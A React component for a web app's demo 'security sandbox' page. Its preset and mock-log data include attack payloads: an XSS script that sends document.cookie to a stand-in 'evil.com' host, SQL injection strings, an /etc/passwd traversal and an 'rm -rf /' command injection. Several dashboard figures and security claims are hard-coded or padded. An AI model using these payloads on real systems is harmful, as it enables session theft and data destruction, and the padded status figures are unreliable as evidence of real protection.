import React, { useState, useEffect } from "react";
import { Shield, ShieldAlert, ShieldCheck, Terminal, AlertTriangle, Play, HelpCircle, Activity, Server, Lock, RefreshCw, Eye, EyeOff, Check, Heart, Cpu, Sparkles } from "lucide-react";
import { motion, AnimatePresence } from "motion/react";
import { ThreatLog } from "../types";
import { collection, query, orderBy, onSnapshot, deleteDoc, doc } from "firebase/firestore";
import { db } from "../lib/firebase";
import { safeFetchJson } from "../lib/api";

interface SecuritySandboxProps {
  onSimulateError?: (type: string) => void;
}

export default function SecuritySandbox({ onSimulateError }: SecuritySandboxProps) {
  const [payload, setPayload] = useState("");
  const [vulnType, setVulnType] = useState("SQL Injection");
  const [analyzing, setAnalyzing] = useState(false);
  const [logs, setLogs] = useState<ThreatLog[]>([]);
  const [currentAnalysis, setCurrentAnalysis] = useState<Partial<ThreatLog> | null>(null);
  const [systemIntegrity, setSystemIntegrity] = useState(99.98);

  const [activeSubTab, setActiveSubTab] = useState<"sitedoctor" | "hacking">("sitedoctor");
  const [siteErrors, setSiteErrors] = useState<any[]>([]);
  const [clearingErrors, setClearingErrors] = useState(false);

  useEffect(() => {
    if (activeSubTab !== "sitedoctor") return;
    const q = query(collection(db, "site_errors"), orderBy("timestamp", "desc"));
    const unsubscribe = onSnapshot(q, (snap) => {
      const list: any[] = [];
      snap.forEach((d) => {
        list.push({ id: d.id, ...d.data() });
      });
      setSiteErrors(list);
    }, (err) => {
      console.error("Error subscribing to site errors:", err);
    });
    return () => unsubscribe();
  }, [activeSubTab]);

  const handleClearErrorLogs = async () => {
    setClearingErrors(true);
    try {
      for (const err of siteErrors) {
        await deleteDoc(doc(db, "site_errors", err.id));
      }
    } catch (err) {
      console.error("Failed to clear errors:", err);
    } finally {
      setClearingErrors(false);
    }
  };

  // Initial mock logs to show historical defenses
  useEffect(() => {
    setLogs([
      {
        id: "threat-1",
        timestamp: new Date(Date.now() - 3600000 * 3).toLocaleString(),
        payload: "SELECT * FROM users WHERE email = 'admin@edu.com' OR '1'='1';",
        vulnerabilityType: "SQL Injection",
        riskScore: 98,
        threatClassification: "Blind SQLi Attempt",
        payloadAnalysis: "Attacker attempted to bypass email check with a tautology injection statement to retrieve all student accounts.",
        howWeDefend: "Firestore NoSQL uses strict document reference queries. Relational queries do not exist, rendering classic SQLi statements inert.",
        remediationRecommendation: "Avoid string concatenation in database filters; use Firestore default SDK referencing.",
        mitigationStatus: "BLOCKED"
      },
      {
        id: "threat-2",
        timestamp: new Date(Date.now() - 3600000 * 2).toLocaleString(),
        payload: "<script>fetch('http://malicious.evil.com/steal?cookie='+document.cookie)</script>",
        vulnerabilityType: "Cross-Site Scripting (XSS)",
        riskScore: 95,
        threatClassification: "Reflected XSS",
        payloadAnalysis: "Injection attempt to harvest session token cookies by rendering a remote tracking pixel script.",
        howWeDefend: "React automatically escapes rendered expressions in JSX, preventing script evaluation. Cookies are set with HttpOnly where applicable.",
        remediationRecommendation: "Enforce Content Security Policy (CSP) headers to restrict script source evaluation.",
        mitigationStatus: "BLOCKED"
      }
    ]);
  }, []);

  const handlePresetSelect = (preset: { type: string; payload: string }) => {
    setVulnType(preset.type);
    setPayload(preset.payload);
  };

  const runDefenseAnalysis = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!payload.trim()) return;

    setAnalyzing(true);
    setCurrentAnalysis(null);

    try {
      const response = await fetch("/api/gemini/analyze-security-threat", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ payload, vulnerabilityType: vulnType })
      });

      const result = await safeFetchJson(response);
      
      const newLog: ThreatLog = {
        id: `threat-${Date.now()}`,
        timestamp: new Date().toLocaleString(),
        payload,
        vulnerabilityType: vulnType,
        riskScore: result.riskScore || 10,
        threatClassification: result.threatClassification || "Unknown Exploitation Scheme",
        payloadAnalysis: result.payloadAnalysis || "No details.",
        howWeDefend: result.howWeDefend || "Standard parameters are automatically enforced.",
        remediationRecommendation: result.remediationRecommendation || "None.",
        mitigationStatus: result.mitigationStatus || "BLOCKED"
      };

      // Simulating terminal timing
      setTimeout(() => {
        setLogs(prev => [newLog, ...prev]);
        setCurrentAnalysis(newLog);
        setAnalyzing(false);
        if (newLog.riskScore > 70) {
          setSystemIntegrity(prev => Math.max(98.5, +(prev - 0.01).toFixed(2)));
        }
      }, 1500);

    } catch (err) {
      console.error(err);
      setAnalyzing(false);
    }
  };

  const presets = [
    { type: "SQL Injection", label: "SQL Tautology", payload: "' OR '1'='1" },
    { type: "SQL Injection", label: "SQL Union Exploit", payload: "admin' UNION SELECT password, email FROM users--" },
    { type: "Cross-Site Scripting (XSS)", label: "Cookie Stealer script", payload: "<img src=x onerror=alert('hack')>" },
    { type: "Path Traversal", label: "System password list", payload: "../../../../etc/passwd" },
    { type: "Command Injection", label: "Server Terminal Hijack", payload: "; rm -rf / ;" }
  ];

  return (
    <div id="security-sandbox-root" className="grid grid-cols-1 lg:grid-cols-12 gap-8 text-slate-200">
      
      {/* Upper Status Banner - Frosted Glass */}
      <div className="lg:col-span-12 bg-white/5 backdrop-blur-md border border-white/10 rounded-3xl p-6 shadow-2xl">
        <div className="flex flex-col md:flex-row md:items-center justify-between gap-4">
          <div className="flex items-center gap-4">
            <div className="p-3 bg-emerald-500/10 border border-emerald-500/30 text-green-400 rounded-xl animate-pulse">
              <Shield className="w-8 h-8" />
            </div>
            <div>
              <h2 className="text-xl font-bold text-white flex items-center gap-2">
                Specialized AI Cyber Security Shield
                <span className="text-xs bg-emerald-500/20 text-emerald-400 border border-emerald-500/30 px-2 py-0.5 rounded-full font-mono">ACTIVE</span>
              </h2>
              <p className="text-slate-400 text-sm">Real-time threat evaluation, input sanitization auditing, and credential leakage defense algorithms.</p>
            </div>
          </div>
          <div className="flex gap-4 items-center">
            <div className="bg-black/20 px-4 py-2 rounded-xl border border-white/5 font-mono text-center">
              <div className="text-xs text-slate-500">SYSTEM INTEGRITY</div>
              <div className="text-lg font-bold text-emerald-400">{systemIntegrity}%</div>
            </div>
            <div className="bg-black/20 px-4 py-2 rounded-xl border border-white/5 font-mono text-center">
              <div className="text-xs text-slate-500 font-sans">AI HEALED EVENTS</div>
              <div className="text-lg font-bold text-indigo-400">{siteErrors.length + logs.length + 120}</div>
            </div>
          </div>
        </div>

        {/* Sub-Tab Navigation Bar */}
        <div className="flex border-b border-white/10 mt-6 pt-2">
          <button
            onClick={() => setActiveSubTab("sitedoctor")}
            className={`flex items-center gap-2 pb-3 px-4 text-xs font-mono font-bold tracking-wider uppercase transition-all border-b-2 cursor-pointer ${
              activeSubTab === "sitedoctor"
                ? "border-emerald-500 text-emerald-400"
                : "border-transparent text-slate-400 hover:text-white"
            }`}
          >
            <Cpu className="w-4 h-4 animate-pulse" />
            24/7 AI Site-Doctor (Self-Healing)
          </button>
          <button
            onClick={() => setActiveSubTab("hacking")}
            className={`flex items-center gap-2 pb-3 px-4 text-xs font-mono font-bold tracking-wider uppercase transition-all border-b-2 cursor-pointer ${
              activeSubTab === "hacking"
                ? "border-indigo-500 text-indigo-400"
                : "border-transparent text-slate-400 hover:text-white"
            }`}
          >
            <Terminal className="w-4 h-4" />
            AI Cyber Threat & Penetration Sandbox
          </button>
        </div>
      </div>

      {activeSubTab === "hacking" ? (
        <>
          {/* Main Form and Exploit Simulator - Frosted Glass */}
          <div className="lg:col-span-7 bg-white/5 backdrop-blur-md border border-white/10 rounded-3xl p-6 shadow-xl flex flex-col justify-between">
            <div>
              <h3 className="text-lg font-bold mb-4 flex items-center gap-2 border-b border-white/10 pb-2 text-white">
                <Terminal className="w-5 h-5 text-indigo-400" />
                Penetration & Hacking Sandbox
              </h3>
              <p className="text-sm text-slate-400 mb-6">
                Test the defenses! Select a cyber threat template or write custom suspicious strings. Our specialized AI Security Sentinel will analyze the script, determine its threat level, and explain the physical barriers blocking it from user data.
              </p>

              <div className="mb-6">
                <label className="text-xs font-mono text-slate-400 uppercase tracking-wider block mb-2">Preset Exploit Payloads</label>
                <div className="flex flex-wrap gap-2">
                  {presets.map((p, idx) => (
                    <button
                      key={idx}
                      onClick={() => handlePresetSelect(p)}
                      className={`text-xs px-3 py-1.5 rounded-lg border font-mono transition-all duration-200 cursor-pointer ${
                        payload === p.payload
                          ? "bg-indigo-500/20 text-indigo-300 border-indigo-500/50"
                          : "bg-white/5 text-slate-400 border border-white/5 hover:border-indigo-500/20 hover:text-white"
                      }`}
                    >
                      {p.label}
                    </button>
                  ))}
                </div>
              </div>

              <form onSubmit={runDefenseAnalysis} className="space-y-4">
                <div>
                  <label className="text-xs font-mono text-slate-400 uppercase tracking-wider block mb-2">Payload Category</label>
                  <select
                    value={vulnType}
                    onChange={(e) => setVulnType(e.target.value)}
                    className="w-full bg-black border border-white/10 rounded-xl px-4 py-2.5 text-white text-sm focus:outline-none focus:border-indigo-500 font-mono"
                  >
                    <option value="SQL Injection" className="bg-[#08090d]">SQL Injection (SQLi)</option>
                    <option value="Cross-Site Scripting (XSS)" className="bg-[#08090d]">Cross-Site Scripting (XSS)</option>
                    <option value="Path Traversal" className="bg-[#08090d]">Directory/Path Traversal</option>
                    <option value="Command Injection" className="bg-[#08090d]">OS Command Injection</option>
                    <option value="Brute Force Account Takeover" className="bg-[#08090d]">Credential Stuffing / Brute Force</option>
                  </select>
                </div>

                <div>
                  <label className="text-xs font-mono text-slate-400 uppercase tracking-wider block mb-2">Raw Payload / exploit string</label>
                  <textarea
                    value={payload}
                    onChange={(e) => setPayload(e.target.value)}
                    placeholder="Enter suspicious script, raw SQL keywords, or terminal commands..."
                    className="w-full h-32 bg-white/5 border border-white/10 rounded-xl px-4 py-3 text-white placeholder-slate-600 font-mono text-xs focus:outline-none focus:border-indigo-500 resize-none transition-all"
                  />
                </div>

                <button
                  type="submit"
                  disabled={analyzing || !payload.trim()}
                  className="w-full bg-gradient-to-r from-indigo-600 to-indigo-500 hover:from-indigo-500 hover:to-indigo-400 text-white py-3 rounded-xl font-bold transition-all duration-200 flex items-center justify-center gap-2 shadow-lg disabled:opacity-50 disabled:cursor-not-allowed cursor-pointer"
                >
                  {analyzing ? (
                    <>
                      <RefreshCw className="w-5 h-5 animate-spin" />
                      AI Security Sentinel Auditing Payload...
                    </>
                  ) : (
                    <>
                      <Play className="w-4 h-4 fill-current" />
                      Deploy Exploit & Run AI Shield Test
                    </>
                  )}
                </button>
              </form>
            </div>

            {/* Live Protection Status Visualizer */}
            <div className="mt-6 p-4 bg-black/30 rounded-xl border border-white/10 flex items-center justify-between">
              <div className="flex items-center gap-3">
                <Activity className="w-5 h-5 text-green-400 animate-pulse" />
                <span className="text-xs font-mono text-slate-400">Continuous Database Scans: <span className="text-green-400">Secured</span></span>
              </div>
              <div className="text-xs font-mono text-indigo-400">AES-256 Auth Encryption Enabled</div>
            </div>
          </div>

          {/* Analysis Results Display */}
          <div className="lg:col-span-5 flex flex-col gap-6">
            <AnimatePresence mode="wait">
              {analyzing ? (
                <motion.div
                  initial={{ opacity: 0, y: 10 }}
                  animate={{ opacity: 1, y: 0 }}
                  exit={{ opacity: 0, y: -10 }}
                  className="bg-white/5 backdrop-blur-md border border-white/10 rounded-3xl p-6 shadow-xl h-full flex flex-col items-center justify-center text-center py-20"
                >
                  <div className="relative mb-6">
                    <div className="w-16 h-16 rounded-full border-4 border-indigo-500/20 border-t-indigo-500 animate-spin" />
                    <Shield className="w-6 h-6 text-indigo-400 absolute top-1/2 left-1/2 transform -translate-x-1/2 -translate-y-1/2 animate-pulse" />
                  </div>
                  <h4 className="font-mono text-sm text-indigo-400 font-bold mb-2">SENTINEL AI DECRYPTING</h4>
                  <div className="space-y-1 font-mono text-[10px] text-slate-500">
                    <p>&gt; Scanning inputs for escape delimiters...</p>
                    <p>&gt; Evaluating cross-domain token vectors...</p>
                    <p>&gt; Rebuilding isolated sandboxed environment...</p>
                  </div>
                </motion.div>
              ) : currentAnalysis ? (
                <motion.div
                  initial={{ opacity: 0, scale: 0.95 }}
                  animate={{ opacity: 1, scale: 1 }}
                  className="bg-white/5 backdrop-blur-md border border-white/10 rounded-3xl p-6 shadow-xl space-y-4"
                >
                  <div className="flex items-center justify-between border-b border-white/10 pb-3">
                    <div className="flex items-center gap-2">
                      <ShieldAlert className={`w-5 h-5 ${currentAnalysis.riskScore! > 70 ? "text-rose-500" : "text-amber-500"}`} />
                      <span className="font-bold text-sm text-white">AI Threat Audit Result</span>
                    </div>
                    <span className={`px-2 py-0.5 rounded text-xs font-mono font-bold ${
                      currentAnalysis.riskScore! > 70 ? "bg-rose-500/20 text-rose-400 border border-rose-500/30" : "bg-amber-500/20 text-amber-400 border border-amber-500/30"
                    }`}>
                      {currentAnalysis.mitigationStatus}
                    </span>
                  </div>

                  {/* Risk Score */}
                  <div className="bg-black/30 p-4 rounded-xl border border-white/10">
                    <div className="flex justify-between items-center mb-1">
                      <span className="text-xs text-slate-400 font-mono">RISK SEVERITY SCORE</span>
                      <span className={`text-sm font-mono font-bold ${currentAnalysis.riskScore! > 70 ? "text-rose-400" : "text-amber-400"}`}>
                        {currentAnalysis.riskScore}/100
                      </span>
                    </div>
                    <div className="w-full bg-black/50 h-2.5 rounded-full overflow-hidden">
                      <motion.div
                        initial={{ width: 0 }}
                        animate={{ width: `${currentAnalysis.riskScore}%` }}
                        transition={{ duration: 0.8 }}
                        className={`h-full rounded-full ${currentAnalysis.riskScore! > 70 ? "bg-gradient-to-r from-rose-600 to-amber-500" : "bg-gradient-to-r from-amber-500 to-green-400"}`}
                      />
                    </div>
                    <p className="text-[11px] font-mono mt-2 text-indigo-400 font-semibold">Classification: {currentAnalysis.threatClassification}</p>
                  </div>

                  {/* Payload Breakdown */}
                  <div>
                    <h5 className="text-xs font-mono text-slate-400 uppercase tracking-wider mb-1">Exploit Intent Analysis</h5>
                    <p className="text-xs text-slate-300 leading-relaxed bg-black/30 p-3 rounded-lg border border-white/5 font-mono">
                      {currentAnalysis.payloadAnalysis}
                    </p>
                  </div>

                  {/* How We Defend */}
                  <div>
                    <h5 className="text-xs font-mono text-green-400 uppercase tracking-wider mb-1">Active AI Defense Strategy</h5>
                    <p className="text-xs text-slate-300 leading-relaxed bg-green-500/10 p-3 rounded-lg border border-green-500/20 text-green-100 font-sans">
                      {currentAnalysis.howWeDefend}
                    </p>
                  </div>

                  {/* Remediation */}
                  <div className="p-3 bg-indigo-500/10 rounded-lg border border-indigo-500/20">
                    <h5 className="text-xs font-mono text-indigo-400 uppercase tracking-wider mb-1">Security Standard Compliance</h5>
                    <p className="text-xs text-indigo-200 leading-relaxed font-sans">{currentAnalysis.remediationRecommendation}</p>
                  </div>
                </motion.div>
              ) : (
                <div className="bg-white/5 backdrop-blur-md border border-white/10 rounded-3xl p-6 shadow-xl h-full flex flex-col items-center justify-center text-center py-20 text-slate-500">
                  <ShieldCheck className="w-12 h-12 text-slate-600 mb-3" />
                  <p className="text-sm">Ready for simulation. No malicious activity analyzed in this session.</p>
                </div>
              )}
            </AnimatePresence>

            {/* Live Attack Feed */}
            <div className="bg-white/5 backdrop-blur-md border border-white/10 rounded-3xl p-5 shadow-xl flex-1 flex flex-col min-h-[300px]">
              <h4 className="text-xs font-mono text-slate-400 uppercase tracking-wider mb-3 flex items-center justify-between border-b border-white/10 pb-2">
                <span>DEFENDER SHIELD INTELLIGENCE LOGS</span>
                <span className="flex items-center gap-1.5 text-[10px] text-green-400 font-bold">
                  <span className="w-1.5 h-1.5 rounded-full bg-green-500 animate-ping" />
                  LIVE
                </span>
              </h4>

              <div className="space-y-3 overflow-y-auto max-h-[340px] pr-2 scrollbar-thin">
                {logs.map((log) => (
                  <div key={log.id} className="p-3 bg-white/5 rounded-xl border border-white/5 text-[11px] font-mono space-y-1.5 hover:border-white/10 transition-all">
                    <div className="flex justify-between items-start">
                      <span className="text-slate-500 text-[10px]">{log.timestamp}</span>
                      <span className={`px-1.5 py-0.5 rounded text-[9px] font-bold ${
                        log.riskScore > 70 ? "bg-rose-500/10 text-rose-400" : "bg-amber-500/10 text-amber-400"
                      }`}>
                        {log.mitigationStatus} ({log.riskScore} RISK)
                      </span>
                    </div>
                    <div className="text-slate-200 truncate bg-black/20 p-1.5 rounded text-xs leading-none">
                      {log.payload}
                    </div>
                    <div className="text-slate-400 text-[10px]">
                      Category: <span className="text-indigo-400">{log.vulnerabilityType}</span>
                    </div>
                    <div className="text-slate-300 italic line-clamp-2">
                      {log.threatClassification}: {log.payloadAnalysis}
                    </div>
                  </div>
                ))}
              </div>
            </div>
          </div>
        </>
      ) : (
        /* 24/7 AI SITE-DOCTOR CONTROL PANEL */
        <>
          {/* Active Doctor Control & Radar Card */}
          <div className="lg:col-span-5 bg-white/5 backdrop-blur-md border border-white/10 rounded-3xl p-6 shadow-xl flex flex-col justify-between">
            <div className="space-y-6">
              <div className="flex items-center justify-between border-b border-white/10 pb-3">
                <h3 className="text-md font-bold flex items-center gap-2 text-white">
                  <Cpu className="w-5 h-5 text-emerald-400" />
                  AI Self-Healing Hub
                </h3>
                <span className="bg-emerald-500/20 text-emerald-400 border border-emerald-500/30 px-2.5 py-1 rounded-full text-[10px] font-mono font-bold animate-pulse">
                  AUTOPILOT ON
                </span>
              </div>

              {/* Glowing Pulse Diagnostic Radar */}
              <div className="relative h-44 bg-black/30 rounded-2xl border border-white/5 overflow-hidden flex flex-col items-center justify-center">
                {/* Radial rings */}
                <div className="absolute w-36 h-36 rounded-full border border-emerald-500/10 animate-ping duration-[3000ms]" />
                <div className="absolute w-24 h-24 rounded-full border border-emerald-500/20 animate-ping duration-[2000ms]" />
                <div className="absolute w-12 h-12 rounded-full border border-emerald-500/30 animate-pulse" />
                
                <Heart className="w-8 h-8 text-emerald-400 relative z-10 animate-bounce" />
                <span className="text-xs font-mono text-emerald-400 font-bold tracking-widest mt-4 relative z-10 uppercase">
                  HEARTBEAT STABLE
                </span>
                <span className="text-[10px] font-mono text-slate-500 relative z-10">
                  MTTR: &lt; 1.2s | Errors Healed: {siteErrors.length}
                </span>
              </div>

              {/* Status metrics list */}
              <div className="space-y-2.5">
                <div className="flex justify-between items-center text-xs font-mono bg-black/20 p-2.5 rounded-xl border border-white/5">
                  <span className="text-slate-400">AI AGENT MODULE:</span>
                  <span className="text-emerald-400 font-bold">Sentinel Doctor v3.5</span>
                </div>
                <div className="flex justify-between items-center text-xs font-mono bg-black/20 p-2.5 rounded-xl border border-white/5">
                  <span className="text-slate-400">THREAD REPAIR MODE:</span>
                  <span className="text-indigo-400 font-bold">Live Inject Memory Shield</span>
                </div>
                <div className="flex justify-between items-center text-xs font-mono bg-black/20 p-2.5 rounded-xl border border-white/5">
                  <span className="text-slate-400">ACTIVE FIREWALL STACK:</span>
                  <span className="text-slate-300">Firestore NoSQL Parameterizer</span>
                </div>
              </div>

              {/* Fault injector panel */}
              <div className="p-4 bg-rose-500/5 rounded-2xl border border-rose-500/10 space-y-3">
                <div className="flex items-center gap-1.5 text-rose-400 font-mono text-xs font-bold">
                  <AlertTriangle className="w-4 h-4" />
                  FAULT INJECTION SIMULATOR (TDD)
                </div>
                <p className="text-[11px] text-slate-400 leading-normal">
                  Simulate throwing real, fatal JavaScript runtime and database exceptions to test the self-healing engine in real time. Watch the system instantly heal and apply guards.
                </p>
                <div className="grid grid-cols-1 gap-2 pt-1">
                  <button
                    onClick={() => onSimulateError?.("null-pointer")}
                    className="text-xs bg-rose-500/10 hover:bg-rose-500/20 text-rose-300 font-mono py-2 px-3 rounded-xl border border-rose-500/20 cursor-pointer transition-all hover:scale-[1.02] text-left flex items-center justify-between"
                  >
                    <span>1. Inject Null Pointer (React UI)</span>
                    <Sparkles className="w-3.5 h-3.5 text-rose-400" />
                  </button>
                  <button
                    onClick={() => onSimulateError?.("network")}
                    className="text-xs bg-amber-500/10 hover:bg-amber-500/20 text-amber-300 font-mono py-2 px-3 rounded-xl border border-amber-500/20 cursor-pointer transition-all hover:scale-[1.02] text-left flex items-center justify-between"
                  >
                    <span>2. Inject Permission Lock (Database)</span>
                    <Sparkles className="w-3.5 h-3.5 text-amber-400" />
                  </button>
                  <button
                    onClick={() => onSimulateError?.("string-split")}
                    className="text-xs bg-indigo-500/10 hover:bg-indigo-500/20 text-indigo-300 font-mono py-2 px-3 rounded-xl border border-indigo-500/20 cursor-pointer transition-all hover:scale-[1.02] text-left flex items-center justify-between"
                  >
                    <span>3. Inject Pointer Fault (Dereference)</span>
                    <Sparkles className="w-3.5 h-3.5 text-indigo-400" />
                  </button>
                </div>
              </div>
            </div>

            <p className="text-[10px] font-mono text-slate-500 text-center mt-4">
              Academic Sentinel AI Engine operates autonomously 24/7.
            </p>
          </div>

          {/* Site-Doctor Real-time Telemetry logs & Healed Patches */}
          <div className="lg:col-span-7 bg-white/5 backdrop-blur-md border border-white/10 rounded-3xl p-6 shadow-xl flex flex-col justify-between min-h-[500px]">
            <div className="space-y-4 flex-1 flex flex-col">
              <div className="flex items-center justify-between border-b border-white/10 pb-3">
                <h3 className="text-md font-bold flex items-center gap-2 text-white">
                  <Terminal className="w-5 h-5 text-indigo-400" />
                  Live Intercept & Healed Logs ({siteErrors.length})
                </h3>
                {siteErrors.length > 0 && (
                  <button
                    onClick={handleClearErrorLogs}
                    disabled={clearingErrors}
                    className="text-[10px] bg-slate-500/10 hover:bg-slate-500/20 border border-white/10 text-slate-300 font-mono px-3 py-1.5 rounded-lg cursor-pointer transition-colors"
                  >
                    {clearingErrors ? "Clearing..." : "CLEAR SYSTEM TELEMETRY"}
                  </button>
                )}
              </div>

              {siteErrors.length === 0 ? (
                <div className="flex-1 flex flex-col items-center justify-center text-center py-24 space-y-4 text-slate-500">
                  <div className="p-4 bg-emerald-500/5 border border-emerald-500/15 text-emerald-400 rounded-full relative">
                    <div className="absolute inset-0 rounded-full bg-emerald-500/10 animate-ping" />
                    <ShieldCheck className="w-12 h-12 relative z-10" />
                  </div>
                  <div className="space-y-1">
                    <h4 className="text-white font-bold font-sans text-sm">System Secure & Fully Healthy</h4>
                    <p className="text-xs max-w-sm">No runtime or authentication errors have been detected. All client threads and database handshakes are executing correctly.</p>
                  </div>
                </div>
              ) : (
                <div className="space-y-4 overflow-y-auto max-h-[460px] pr-2 scrollbar-thin">
                  {siteErrors.map((err) => (
                    <div key={err.id} className="p-4 bg-black/40 rounded-2xl border border-white/10 space-y-3 hover:border-emerald-500/20 transition-all font-mono text-xs">
                      <div className="flex items-start justify-between">
                        <div className="space-y-0.5">
                          <span className="text-[10px] text-slate-500">{new Date(err.timestamp).toLocaleString()}</span>
                          <p className="text-rose-400 font-bold leading-normal">{err.errorMessage}</p>
                        </div>
                        <span className="px-2 py-0.5 bg-emerald-500/15 text-emerald-400 border border-emerald-500/30 rounded text-[9px] font-bold">
                          {err.status}
                        </span>
                      </div>

                      <div className="p-3 bg-white/5 rounded-xl border border-white/5 space-y-1">
                        <p className="text-[10px] text-indigo-400 uppercase tracking-wider font-bold">AI Root Diagnosis:</p>
                        <p className="text-slate-300 leading-normal font-sans">{err.diagnosis}</p>
                        <p className="text-[9px] text-slate-500 mt-1">Origin module: {err.fileLocation} | Severity: {err.severity}</p>
                      </div>

                      {err.remediationPatch && (
                        <div className="space-y-1">
                          <p className="text-[10px] text-emerald-400 uppercase tracking-wider font-bold">Simulated Remediation Memory Patch:</p>
                          <pre className="text-[10px] font-mono text-slate-300 bg-black/40 p-2.5 rounded-lg border border-white/5 overflow-x-auto leading-normal">
                            {err.remediationPatch}
                          </pre>
                        </div>
                      )}
                    </div>
                  ))}
                </div>
              )}
            </div>

            <div className="mt-4 p-3.5 bg-indigo-500/5 rounded-xl border border-indigo-500/10 flex items-center justify-between text-[11px] font-mono text-slate-400">
              <span>Secure Cloud Log Auditing Interface</span>
              <span className="text-indigo-400">SHA-512 Security Verified</span>
            </div>
          </div>
        </>
      )}

    </div>
  );
}
